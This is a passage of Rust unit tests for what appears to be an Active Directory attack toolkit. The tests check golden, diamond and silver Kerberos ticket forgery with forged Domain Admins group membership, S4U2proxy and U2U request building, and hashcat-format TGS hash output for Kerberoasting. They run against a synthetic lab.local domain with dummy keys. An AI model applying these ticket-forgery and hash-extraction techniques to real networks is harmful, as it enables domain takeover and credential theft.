        let kirbi = forge_golden("bob", "lab.local", "S-1-5-21-100-200-300", 1101, &[513], &key, 23, 2, 3650).unwrap();
        let diamond = forge_diamond(&kirbi, &key, &[512]).unwrap();
        let ticket_der = extract_ticket_from_kirbi(&diamond).unwrap();
        let ticket = parse_ticket(&ticket_der).unwrap();
        let plain = rc4_hmac_decrypt(&key, 2, &ticket.cipher).unwrap();
        let part = parse_enc_ticket_part(&plain).unwrap();
        let pac = part.pac.unwrap();
        let li = crate::pac::extract_logon_info(&pac).unwrap();
        let parsed = crate::pac::parse_logon_info(li).unwrap();
        assert_eq!(parsed.user_name, "bob");
        assert!(parsed.group_rids.contains(&512));
        assert!(parsed.group_rids.contains(&513));
    }

    #[test]
    fn silver_roundtrip() {
        let key = [0x44u8; 16];
        let kirbi = forge_silver(
            "Administrator",
            "lab.local",
            "S-1-5-21-100-200-300",
            500,
            &[512, 513],
            &key,
            23,
            "cifs/host.lab.local",
            2,
            3650,
        )
        .unwrap();
        let ticket_der = extract_ticket_from_kirbi(&kirbi).unwrap();
        let ticket = parse_ticket(&ticket_der).unwrap();
        assert_eq!(ticket.sname_parts, vec!["cifs".to_string(), "host.lab.local".to_string()]);
        let plain = rc4_hmac_decrypt(&key, 2, &ticket.cipher).expect("silver ticket decrypts with svc key");
        let part = parse_enc_ticket_part(&plain).unwrap();
        assert_eq!(part.cname, "Administrator");
        assert!(part.pac.is_some());
    }

    #[test]
    fn pa_for_user_checksum_verifies() {
        let sk = [0x5Au8; 16];
        let pa = pa_for_user(&sk, "alice", "LAB.LOCAL");
        // PA-DATA SEQUENCE { [1] 129, [2] OCTET }
        let mut p = 0;
        let (_t, vs, vl) = read_tlv(&pa, &mut p).unwrap();
        let range = vs..vs + vl;
        assert_eq!(ctx_int(&pa, range.clone(), 1), Some(129));
        let inner = ctx_octet(&pa, range.clone(), 2).unwrap();
        let mut data = Vec::new();
        data.extend_from_slice(&10i32.to_le_bytes());
        data.extend_from_slice(b"alice");
        data.extend_from_slice(b"LAB.LOCAL");
        data.extend_from_slice(b"Kerberos");
        let derived = bloodyad::ntlm::hmac_md5(&sk, &17u32.to_le_bytes());
        let expect = bloodyad::ntlm::hmac_md5(&derived, &data);
        assert!(
            inner.windows(16).any(|w| w == expect.as_slice()),
            "PA-FOR-USER checksum must be the RC4 Kerberos checksum (usage 17)"
        );
    }

    #[test]
    fn s4u2proxy_request_shape() {
        let sk = [0x33u8; 16];
        let evidence = vec![0x61u8, 0x03, 0x02, 0x01, 0x05]; // dummy ticket bytes
        let req = build_tgs_req_ext(
            &[0x61, 0x03, 0x02, 0x01, 0x05],
            &sk,
            23,
            "svc",
            "LAB.LOCAL",
            2,
            &["cifs", "host.lab.local"],
            till_10h(),
            &[pa_pac_options_rbcd()],
            KDCOPT_FORWARDABLE | KDCOPT_RENEWABLE | KDCOPT_CANONICALIZE | KDCOPT_CNAME_IN_ADDL_TKT,
            Some(&evidence),
        );
        assert_eq!(req[0], 0x6C); // TGS-REQ application tag
        // evidence ticket bytes present (additional-tickets)
        assert!(req.windows(evidence.len()).any(|w| w == evidence.as_slice()));
        // combined options Forwardable|Renewable|Canonicalize|CnameInAddlTkt = 0x40830000
        assert!(req.windows(4).any(|w| w == [0x40, 0x83, 0x00, 0x00]));
        // PA-PAC-OPTIONS type 167 present (DER INTEGER 167 = 00 A7)
        assert!(req.windows(2).any(|w| w == [0x00, 0xA7]));
    }

    #[test]
    fn golden_aes128_roundtrip() {
        let key = [0x77u8; 16];
        let kirbi = forge_golden(
            "Administrator",
            "lab.local",
            "S-1-5-21-100-200-300",
            500,
            &[512, 513],
            &key,
            17,
            2,
            3650,
        )
        .unwrap();
        let ticket_der = extract_ticket_from_kirbi(&kirbi).unwrap();
        let ticket = parse_ticket(&ticket_der).unwrap();
        assert_eq!(ticket.etype, 17);
        let plain = krb_decrypt(&key, 17, 2, &ticket.cipher).expect("AES ticket decrypts");
        let part = parse_enc_ticket_part(&plain).unwrap();
        assert_eq!(part.cname, "Administrator");
        assert_eq!(part.session_key.len(), 16);
        let pac = part.pac.expect("PAC present");
        // AES PAC signatures (12 bytes, usage 17 with Kc derivation)
        let count = u32::from_le_bytes(pac[0..4].try_into().unwrap()) as usize;
        let mut server_off = 0;
        for i in 0..count {
            let o = 8 + i * 16;
            let t = u32::from_le_bytes(pac[o..o + 4].try_into().unwrap());
            let off = u64::from_le_bytes(pac[o + 8..o + 16].try_into().unwrap()) as usize;
            if t == crate::pac::PAC_SERVER_CHECKSUM {
                server_off = off + 4;
            }
        }
        let mut copy = pac.clone();
        for i in 0..12 {
            copy[server_off + i] = 0;
        }
        // zero the KDC sig too
        for i in 0..count {
            let o = 8 + i * 16;
            let t = u32::from_le_bytes(pac[o..o + 4].try_into().unwrap());
            if t == crate::pac::PAC_PRIVSVR_CHECKSUM {
                let off = u64::from_le_bytes(pac[o + 8..o + 16].try_into().unwrap()) as usize + 4;
                for j in 0..12 {
                    copy[off + j] = 0;
                }
            }
        }
        let expect = crate::pac::pac_checksum(&key, &copy, 17);
        assert_eq!(&pac[server_off..server_off + 12], &expect[..12]);
    }

    #[test]
    fn tgs_hashcat_format() {
        let rep = KrbRep {
            etype: 23,
            cipher: vec![0xBB; 48],
            ticket_etype: 23,
            ticket_cipher: vec![0x11; 16].into_iter().chain(vec![0x22; 32]).collect(),
            sname: "cifs/host".into(),
        };
        let h = tgs_hashcat("alice", "LAB", "cifs/host.lab", &rep);
        assert!(h.starts_with("$krb5tgs$23$*alice$LAB$cifs/host.lab$*"));
        assert!(h.contains("11111111111111111111111111111111"));
    }

    fn contains(hay: &[u8], needle: &[u8]) -> bool {
        hay.windows(needle.len()).any(|w| w == needle)
    }

    #[test]
    fn u2u_tgs_req_shape() {
        // synthetic TGT DER with a recognizable marker
        let marker = b"UNIQUE-TGT-MARKER-0123456789";
        let mut tgt = vec![0x61, 0x30];
        tgt.extend_from_slice(marker);
        let session_key = [0x42u8; 16];
        let req = build_tgs_req_u2u(&tgt, &session_key, 23, "alice", "LAB.LOCAL", 1_800_000_000);
        // additional-tickets carries the TGT verbatim
        assert!(contains(&req, marker));
        // enc-tkt-in-skey: options byte3 = 0x18 present in the BIT STRING
        assert!(contains(&req, &[0x03, 0x05, 0x07, 0x52, 0x00, 0x00, 0x18]));
        // application tag 12 wrapper
        assert_eq!(req[0], 0x6C);
    }

    #[test]
    fn parse_ticket_enc_part_roundtrip() {
        // Build a synthetic KDC-REP: SEQ { [7] Ticket{ [3] EncPart{etype,cipher} } }
        let enc = seq(&[
            &ctx(0, &integer(18)),
            &ctx(2, &tlv(0x04, &[0xABu8; 40])),
        ]);
        // Ticket ::= [APPLICATION 1] IMPLICIT SEQUENCE: 0x61 wraps fields directly
        let ticket_fields = [
            ctx(0, &integer(5)),
            ctx(1, &general_string("LAB.LOCAL")),
            ctx(3, &enc),
        ]
        .concat();
        let ticket = tlv(0x61, &ticket_fields);
        let rep_body = seq(&[&ctx(7, &ticket)]);
        let rep = tlv(0x7E, &rep_body); // TGS-REP application tag 30
        let (etype, cipher) = parse_ticket_enc_part(&rep).expect("ticket enc-part");
        assert_eq!(etype, 18);
        assert_eq!(cipher, vec![0xABu8; 40]);
    }
}
